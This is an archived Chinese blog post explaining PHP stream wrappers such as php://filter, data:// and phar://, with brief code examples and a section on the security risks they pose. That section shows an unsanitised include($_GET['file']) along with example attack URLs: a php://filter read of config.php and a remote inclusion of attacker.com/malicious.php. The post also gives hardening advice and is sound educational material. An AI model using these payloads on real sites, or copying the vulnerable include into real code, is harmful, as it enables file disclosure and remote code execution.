---
title: PHP伪协议详解与常见应用场景总结
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/02/10/php-wei-xie-yi-xiang-jie-yu-chang-jian-ying-yong-chang-jing-zong-jie
published_at: '2026-02-10'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: PHP伪协议详解与常见应用场景总结 参考： ctf必须知道的php伪协议总结！！…
license: 版权归原作者所有
content_hash: sha256:a7ea2fb5ba4dcd89cd6c7438f94d441480f0e45919d6fce1df7333ef1569d81a
---

> **原文标题**：PHP伪协议详解与常见应用场景总结
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/02/10/php-wei-xie-yi-xiang-jie-yu-chang-jian-ying-yong-chang-jing-zong-jie>
> **发布日期**：2026-02-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2026年2月10日2026年2月10日[工具与笔记](https://grrchmy.cn/category/%e5%b7%a5%e5%85%b7%e4%b8%8e%e7%ac%94%e8%ae%b0/)

# PHP伪协议详解与常见应用场景总结

参考：[ctf必须知道的php伪协议总结！！ – 知乎](https://zhuanlan.zhihu.com/p/686151790)

[PHP伪协议深度解析：绕过限制与安全风险-CSDN博客](https://blog.csdn.net/cosmoslin/article/details/120695429)

## 一、什么是PHP伪协议

PHP伪协议（PHP Wrappers）是PHP提供的一种特殊URL风格的协议，用于访问不同类型的资源。它们允许开发者在不编写额外代码的情况下，直接通过文件系统函数（如`file_get_contents()`、`fopen()`等）访问各种资源，包括本地文件、远程URL、数据流等。

PHP伪协议的基本语法格式为：

```
协议://资源路径
```

## 二、常用PHP伪协议详解

### 1. file:// 本地文件系统协议

- **功能**：访问本地文件系统
- **使用场景**：读取本地文件内容
- 示例

：

`// 读取本地文件$content = file_get_contents('file:///var/www/html/config.php');echo $content;`

### 2. http:///https:// 网络协议

- **功能**：访问HTTP/HTTPS协议的资源
- **使用场景**：获取远程服务器上的文件或数据
- 示例

`// 读取远程API数据$data = file_get_contents('https://api.example.com/data.json');$json = json_decode($data, true);`

### 3. php:// 输入输出流协议

PHP提供了多个`php://`系列的伪协议，用于处理输入输出流：

#### (1) php://stdin 标准输入

- **功能**：读取标准输入流
- **使用场景**：命令行脚本中获取用户输入
- 示例

：

`// 命令行中读取用户输入echo "请输入您的姓名: ";$name = fgets(STDIN); // 等同于 fgets(fopen('php://stdin', 'r'));echo "您好，" . trim($name);`

#### (2) php://stdout 标准输出

- **功能**：写入标准输出流
- **使用场景**：命令行脚本中输出内容

#### (3) php://stderr 标准错误输出

- **功能**：写入标准错误流
- **使用场景**：命令行脚本中输出错误信息

#### (4) php://input 原始输入流

- **功能**：读取HTTP请求的原始数据（POST数据等）
- **使用场景**：处理非表单格式的HTTP请求（如JSON、XML等）
- 示例

`// 处理JSON格式的POST请求$json = file_get_contents('php://input');$data = json_decode($json, true);`

#### (5) php://output 输出缓冲区

- **功能**：写入输出缓冲区
- **使用场景**：在输出缓冲中捕获内容

#### (6) php://filter 过滤器协议

- **功能**：对文件内容进行过滤处理
- **使用场景**：读取文件并进行编码/解码处理
- **语法**：`php://filter/[过滤器链]/resource=文件路径`
- 示例

`// 读取文件并进行base64编码$content = file_get_contents('php://filter/read=convert.base64-encode/resource=config.php'); // 读取文件并进行rot13编码$content = file_get_contents('php://filter/read=string.rot13/resource=config.php'); // 先base64编码再rot13编码$content = file_get_contents('php://filter/read=convert.base64-encode|string.rot13/resource=config.php');`

### 4. data:// 数据协议

- **功能**：直接传递数据
- **使用场景**：在URL中直接嵌入数据
- **语法**：`data://[MIME类型][;base64],数据内容`
- 示例

`// 直接读取字符串数据$content = file_get_contents('data://text/plain,Hello World!'); // 读取base64编码的数据$content = file_get_contents('data://text/plain;base64,SGVsbG8gV29ybGQh');`

### 5. zip:// 压缩文件协议

- **功能**：访问ZIP压缩文件中的内容
- **使用场景**：读取ZIP文件中的特定文件
- **语法**：`zip://压缩文件路径#文件名称`
- 示例

`// 读取zip文件中的文件$content = file_get_contents('zip://archive.zip#file.txt');`

### 6. phar:// PHAR归档协议

- **功能**：访问PHAR归档文件中的内容
- **使用场景**：读取PHAR包中的文件
- **语法**：`phar://归档文件路径/文件名称`
- 示例

`// 读取phar文件中的文件$content = file_get_contents('phar://app.phar/index.php');`

## 三、PHP伪协议的安全注意事项

1. **文件包含漏洞风险**：

- 如果对用户输入的文件名或路径没有进行严格过滤，攻击者可能利用`file://`、`php://filter`等协议读取敏感文件
- 示例：

  `// 不安全的代码，$file由用户输入$file = $_GET['file'];include($file); // 攻击者可以通过以下方式读取敏感文件// http://example.com/?file=php://filter/read=convert.base64-encode/resource=config.php`

2. **远程代码执行风险**：

- 如果允许使用`http://`协议包含远程文件，攻击者可能上传恶意PHP文件到自己的服务器，然后通过包含该文件执行恶意代码
- 示例：

  `// 不安全的代码，允许包含远程文件$file = $_GET['file'];include($file); // 攻击者可以通过以下方式执行恶意代码// http://example.com/?file=http://attacker.com/malicious.php`

3. **安全配置建议**：

- 禁用`allow_url_fopen`和`allow_url_include`配置（在php.ini中设置为Off）
- 对用户输入的文件路径进行严格过滤和验证
- 限制文件包含的目录范围（使用`open_basedir`配置）

## 四、PHP伪协议的应用场景总结

| 协议 | 主要应用场景 |
| --- | --- |
| file:// | 本地文件读取 |
| http:///https:// | 远程资源获取 |
| php://input | 处理非表单POST数据 |
| php://filter | 文件内容过滤处理 |
| data:// | 直接数据传递 |
| zip:// | ZIP文件内容读取 |
| phar:// | PHAR归档内容读取 |

[PHP伪协议详解与常见应用场景总结](https://grrchmy.cn/2026/02/10/php-wei-xie-yi-xiang-jie-yu-chang-jian-ying-yong-chang-jing-zong-jie/)
<https://grrchmy.cn/2026/02/10/php-wei-xie-yi-xiang-jie-yu-chang-jian-ying-yong-chang-jing-zong-jie/>

作者
:   清屿

发布于
:   2026年2月10日

更新于
:   2026年2月10日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#PHP](https://grrchmy.cn/tag/php/)
